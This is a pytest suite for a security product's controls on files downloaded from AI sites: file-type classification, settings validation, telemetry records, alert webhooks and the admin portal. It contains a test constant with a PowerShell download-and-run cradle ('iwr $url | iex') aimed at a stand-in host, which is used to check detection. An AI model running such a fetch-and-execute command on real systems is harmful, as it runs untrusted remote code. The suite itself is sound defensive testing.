"""Downloads from AI sites, server (docs/specs/ai-download-controls.md, task 1).

Script samples are harmless strings that only match the patterns: example.test
hosts, made-up paths, no real payloads.
"""
from __future__ import annotations

import asyncio
import pathlib
import uuid
from unittest.mock import AsyncMock, patch

import pytest

from core import ai_download as dl

ROOT = pathlib.Path(__file__).resolve().parents[1]
SETTINGS = "/v1/tenant/me/download-controls"
EXT = "/v1/shield/extension-settings"
CRADLE = "$url = 'https://example.test/a.ps1'\niwr $url | iex\nWrite-Host done\n"
HASH = "ab" * 32


# ── types ───────────────────────────────────────────────────────────────────

@pytest.mark.parametrize("name,mime,kind", [
    ("setup.exe", "", "executable"), ("Tool.DMG", "", "executable"), ("x.jar", "", "executable"),
    ("fix.ps1", "", "script"), ("run.bat", "", "script"), ("a.sh", "", "script"), ("disk.iso", "", "script"),
    ("out.zip", "", "archive"), ("a.tar.gz", "", "archive"),
    ("report.pdf", "", "document"), ("data.csv", "", "document"), ("deck.pptx", "", "document"),
    ("noext", "", "other"), ("photo.png", "", "other"),
    ("report.pdf.exe", "", "executable"),                       # double extension: worst wins
    ("invoice.exe.pdf", "", "executable"),
    ("notes.txt", "application/x-msdownload", "executable"),    # MIME disagrees: worst wins
    ("data.json", "application/zip", "archive"),
    ("setup.exe", "text/plain", "executable"),                  # a mild MIME never lowers it
    ("C:\\Users\\ana\\Downloads\\fix.ps1", "", "script"),
])
def test_classify(name, mime, kind):
    assert dl.classify(name, mime) == kind


def test_the_table_matches_the_spec_and_has_no_overlaps():
    exts = [e for v in dl.KIND_EXTS.values() for e in v]
    assert len(exts) == len(set(exts))
    for e in ("exe", "msi", "ps1", "vbs", "hta", "lnk", "zip", "cab", "pdf", "xlsm", "html"):
        assert e in dl.EXT_KIND


def test_base_name_never_keeps_a_path():
    assert dl.base_name("/Users/ana/Downloads/a.ps1") == "a.ps1"
    assert dl.base_name("C:\\Users\\ana\\Downloads\\b.exe") == "b.exe"
    assert len(dl.base_name("x" * 400)) == 255


def test_warning_text():
    assert (dl.warning("script", "fix.ps1", "https://chatgpt.com/c/1", ["download_and_run"])
            == "This PowerShell script came from ChatGPT and downloads and runs code.")
    assert dl.warning("executable", "a.exe", "claude.ai", []) == "This program came from Claude."
    assert "an AI site" in dl.warning("script", "a.sh", "", [])


# ── settings ────────────────────────────────────────────────────────────────

def test_absent_block_is_off_with_the_spec_defaults():
    s = dl.normalize_settings(None)
    assert s == {"enabled": False, "executables": "warn", "scripts": "warn", "archives": "log",
                 "documents": "off", "check_script_content": True, "edr_handoff": True}
    assert dl.tenant_settings({}) is None


def test_strict_validation():
    _, errors = dl.validate_settings({"enabled": "yes", "scripts": "maybe", "surprise": 1})
    assert len(errors) == 3
    s, errors = dl.validate_settings({"enabled": True, "executables": "block"})
    assert not errors and s["executables"] == "block"


def test_kill_switch(monkeypatch):
    cfg = {dl.CONFIG_KEY: {"enabled": True}}
    assert dl.tenant_settings(cfg) is not None
    monkeypatch.setenv(dl.KILL_ENV, "off")
    assert dl.tenant_settings(cfg) is None


# ── the record ──────────────────────────────────────────────────────────────

def test_the_record_keeps_only_checked_fields():
    rec = dl.download_record({
        "destination": "https://chatgpt.com/c/1", "file_name": "C:\\Users\\ana\\Downloads\\fix.ps1",
        "kind": "document", "size": "1234", "sha256": HASH.upper(), "download_action": "warn",
        "script_verdict": "risky", "user_choice": "keep",
        "edr": {"engine": "defender", "result": "threat", "threat": "Trojan:Test/Example"}})
    assert rec["site"] == "chatgpt.com" and rec["name"] == "fix.ps1"
    assert rec["kind"] == "script"                     # the client cannot lower the kind
    assert rec["size"] == 1234 and rec["sha256"] == HASH
    assert rec["edr"] == {"engine": "defender", "result": "threat", "threat": "Trojan:Test/Example"}
    assert dl.flagged(rec)
    junk = dl.download_record({"sha256": "not-a-hash", "download_action": "nuke", "edr": "x",
                               "script_verdict": "?", "user_choice": "maybe", "size": "big"})
    assert junk["sha256"] == "" and junk["action"] == "log" and junk["edr"]["result"] == "not_run"
    assert junk["script_verdict"] == "not_checked" and junk["user_choice"] == "" and junk["size"] == 0
    assert not dl.flagged(junk)


# ── the route ───────────────────────────────────────────────────────────────

@pytest.fixture(scope="module")
def app():
    import config.schema as cs
    saved = cs.config
    with patch("storage.tenant_store._get_redis", return_value=None):
        from core.app import create_app
        yield create_app()
    cs.config = saved


def _client(app, controls=None, **extra):
    from starlette.testclient import TestClient
    from storage.tenant_store import create_tenant
    t = "dl" + uuid.uuid4().hex[:10]
    key = "sk-dl-" + uuid.uuid4().hex
    cfg = {"name": t, "input_guardrails": {}, **extra}
    if controls is not None:
        cfg[dl.CONFIG_KEY] = controls
    create_tenant(t, cfg, api_keys=[key])
    return TestClient(app, headers={"X-API-Key": key, "X-Device-Id": "laptop-1", "X-Agent-ID": "ana"})


def _post(c, output="", **ctx):
    body = {"output": output, "context": {"source": "ai_download", "destination": "chatgpt.com", **ctx}}
    r = c.post("/guardrails/output", json=body)
    assert r.status_code == 200, r.text
    return r.json()


def test_off_by_default(app):
    with patch("api.routes_classify_output.audit_logger.log", new=AsyncMock()) as log:
        out = _post(_client(app), CRADLE, file_name="fix.ps1")
        rec = _post(_client(app), file_name="fix.ps1", download_action="block")
    assert out["inspection"] == "off" and rec["inspection"] == "off"
    log.assert_not_awaited()


def test_a_risky_script_is_warned_with_what_it_does(app):
    c = _client(app, {"enabled": True, "scripts": "log"})
    with patch("api.routes_classify_output.audit_logger.log", new=AsyncMock()) as log:
        out = _post(c, CRADLE, file_name="fix.ps1")
    log.assert_not_awaited()                           # a check writes no row; the record does
    assert out["script_verdict"] == "risky" and out["download_action"] == "warn"   # log raised to warn
    assert out["action"] == "warn" and out["safe"] is True
    assert out["risky_categories"] == ["download_and_run"]
    assert out["reason"] == "This PowerShell script came from ChatGPT and downloads and runs code."
    assert CRADLE not in str(out)


def test_block_stays_block_and_clean_scripts_keep_the_type_action(app):
    c = _client(app, {"enabled": True, "scripts": "block"})
    out = _post(c, CRADLE, file_name="fix.ps1")
    assert out["download_action"] == "block" and out["safe"] is False
    clean = _post(_client(app, {"enabled": True, "scripts": "log"}), "Write-Host 'hello'\nGet-Date\n",
                  file_name="hello.ps1")
    assert clean["script_verdict"] == "clean" and clean["download_action"] == "log" and clean["action"] == "pass"


def test_content_checks_can_be_off_and_non_scripts_are_not_read(app):
    off = _post(_client(app, {"enabled": True, "check_script_content": False}), CRADLE, file_name="fix.ps1")
    assert off["script_verdict"] == "not_checked" and off["download_action"] == "warn"
    doc = _post(_client(app, {"enabled": True}), CRADLE, file_name="notes.txt")
    assert doc["script_verdict"] == "not_checked" and doc["download_kind"] == "document"
    assert doc["download_action"] == "off"


def test_the_record_is_one_telemetry_row_without_the_path(app):
    c = _client(app, {"enabled": True})
    with patch("api.routes_classify_output.audit_logger.log", new=AsyncMock()) as log, \
            patch.object(dl, "schedule_event", return_value=True) as ev:
        out = _post(c, file_name="C:\\Users\\ana\\Downloads\\fix.ps1", size=88, sha256=HASH,
                    download_action="warn", script_verdict="risky", user_choice="keep",
                    edr={"engine": "defender", "result": "clean"}, reported_by="device-agent")
    assert out["logged"] is True and out["flagged"] is True
    row = log.await_args.args[0]
    meta = row["metadata"]
    assert meta["stage"] == "ai_download" and meta["download"]["name"] == "fix.ps1"
    assert meta["download"]["sha256"] == HASH and meta["reported_by"] == "device-agent"
    assert row["action_taken"] == "warn" and row["guardrails_triggered"] == ["risky_script"]
    assert "Users" not in str(row) and "ana" not in str(meta["download"])
    assert ev.call_args.kwargs == {"user": "ana", "device_id": "laptop-1"}


def test_other_output_callers_are_untouched(app):
    c = _client(app, {"enabled": True})
    r = c.post("/guardrails/output", json={"context": {"source": "something_else"}})
    assert r.status_code == 400


# ── the event ───────────────────────────────────────────────────────────────

def test_flagged_downloads_raise_the_event_under_a_tenant_cap(monkeypatch):
    counts: dict = {}

    def incr(key, ttl):
        counts[key] = counts.get(key, 0) + 1
        return counts[key]
    from core.dlp import devices as dv
    monkeypatch.setattr(dv, "_incr", incr)
    monkeypatch.setenv("SHIELD_DOWNLOAD_ALERTS_PER_MINUTE", "2")
    rec = dl.download_record({"destination": "claude.ai", "file_name": "a.exe", "download_action": "block"})
    got = [dl.event_payload("t1", rec, user="ana", device_id="d1", now=600.0) for _ in range(5)]
    assert [g and g.get("reason") for g in got] == [None, None, "more", None, None]
    assert got[0]["name"] == "a.exe" and got[0]["user"] == "ana" and got[0]["kind"] == "executable"


def test_schedule_only_for_flagged_and_dispatches_in_the_background(monkeypatch):
    import core.feature_flags as ff
    monkeypatch.setattr(ff, "WEBHOOKS_ENABLED", True)
    monkeypatch.setattr(dl, "event_payload", lambda *a, **k: {"name": "a.exe"})
    sent = []

    async def dispatch(tenant, event, payload):
        sent.append((tenant, event, payload))
    monkeypatch.setattr("core.webhook_dispatcher.dispatch_event", dispatch)
    quiet = dl.download_record({"file_name": "a.pdf", "download_action": "log"})
    loud = dl.download_record({"file_name": "a.exe", "download_action": "block"})

    async def run():
        assert dl.schedule_event("t1", quiet, user="", device_id="") is False
        assert dl.schedule_event("t1", loud, user="", device_id="") is True
        await asyncio.sleep(0.05)
    asyncio.run(run())
    assert sent == [("t1", dl.EVENT, {"name": "a.exe"})]


def test_the_event_is_a_webhook_choice():
    from api.routes_webhooks import VALID_EVENTS
    assert dl.EVENT in VALID_EVENTS
    assert f'value="{dl.EVENT}"' in (ROOT / "static" / "tenant.html").read_text()


# ── settings API and the extension settings ────────────────────────────────

def test_settings_start_off_then_save(app):
    c = _client(app)
    got = c.get(SETTINGS).json()
    assert got["settings"]["enabled"] is False and got["actions"] == list(dl.ACTIONS)
    assert "ps1" in got["kinds"]["script"]
    saved = c.put(SETTINGS, json={"enabled": True, "archives": "warn"})
    assert saved.status_code == 200, saved.text
    assert saved.json()["settings"]["archives"] == "warn" and saved.json()["settings"]["scripts"] == "warn"
    assert _post(c, CRADLE, file_name="fix.ps1")["script_verdict"] == "risky"


@pytest.mark.parametrize("bad", [{"scripts": "nuke"}, {"enabled": 1}, {"surprise": True}])
def test_bad_values_are_refused(app, bad):
    r = _client(app).put(SETTINGS, json=bad)
    assert r.status_code == 422 and r.json()["detail"]["errors"]


def test_a_viewer_cannot_change_it(app, monkeypatch):
    c = _client(app)
    viewer = {"sub": "v1", "email": "viewer", "is_admin": False, "issuer": "votal-password"}
    monkeypatch.setattr("core.auth.portal_principal", lambda request: viewer)
    assert c.put(SETTINGS, json={"enabled": True}).status_code == 403


def test_extension_settings_carry_download_controls(app, monkeypatch):
    c = _client(app, {"enabled": True, "executables": "block"})
    got = c.get(EXT).json()["download_controls"]
    assert got["enabled"] is True and got["executables"] == "block"
    assert _client(app).get(EXT).json()["download_controls"]["enabled"] is False
    monkeypatch.setenv(dl.KILL_ENV, "off")
    assert c.get(EXT).json()["download_controls"]["enabled"] is False


def test_the_admin_plane_has_the_card_api():
    import admin_app
    from starlette.testclient import TestClient
    from storage.tenant_store import create_tenant
    t, key = "dl" + uuid.uuid4().hex[:10], "sk-dl-" + uuid.uuid4().hex
    create_tenant(t, {"name": t}, api_keys=[key])
    assert TestClient(admin_app.app, headers={"X-API-Key": key}).get(SETTINGS).status_code == 200


def test_portal_card_loads_with_the_policies_page_and_saves_every_field():
    import re
    html = (ROOT / "static" / "tenant.html").read_text()
    assert 'id="dl-card"' in html and "cpcLoad(); dlLoad(); }" in html
    save = re.search(r"^async function dlSave\(\)[\s\S]*?^}", html, re.M).group(0)
    for field in ("enabled", "check_script_content", "edr_handoff"):
        assert f"{field}:" in save, field
    assert "const DL_KINDS = ['executables', 'scripts', 'archives', 'documents'];" in html
    for k in dl.DEFAULTS:
        assert f'id="dl-{k}"' in html


# ── the extension's table is the server's (task 2) ──────────────────────────

def test_the_extension_sorts_downloads_with_the_same_table():
    import re
    js = (ROOT / "examples" / "browser-extension" / "download_kind.js").read_text()
    block = js[js.index("const KIND_EXTS = {"):js.index("};", js.index("const KIND_EXTS = {"))]
    ext = {k: tuple(re.findall(r'"([a-z0-9]+)"', body))
           for k, body in re.findall(r"(\w+): \[([^\]]*)\]", block)}
    assert ext == dl.KIND_EXTS
    mblock = js[js.index("const MIME_KIND = {"):js.index("};", js.index("const MIME_KIND = {"))]
    assert dict(re.findall(r'"([^"]+)": "(\w+)"', mblock)) == dl.MIME_KIND


# ── the customer guide matches the code (task 4) ────────────────────────────

def test_the_customer_guide_matches_the_code():
    import json
    import re
    doc = (ROOT / "docs" / "ai-download-controls.md").read_text()
    html = (ROOT / "static" / "tenant.html").read_text()
    assert "—" not in doc and "–" not in doc                  # no em or en dashes
    for kind, label in (("executable", "Programs and installers"), ("script", "Scripts"),
                        ("archive", "Archives")):
        row = next(line for line in doc.splitlines() if line.startswith(f"| {label} |"))
        assert row.split("|")[2].strip().split(", ") == list(dl.KIND_EXTS[kind]), kind
    body = re.search(r"-d '(\{[^']*\})'", doc).group(1)
    settings, errors = dl.validate_settings(json.loads(body))
    assert not errors and settings == {**dl.normalize_settings(None), "enabled": True}
    for label in ("Downloads from AI sites", "Turn on download controls", "Read scripts",
                  "Hash each file and ask Microsoft Defender to scan it"):
        assert label in doc and label in html, label
    assert "ai_download_flagged" in doc and "SHIELD_DOWNLOAD_CONTROLS=off" in doc
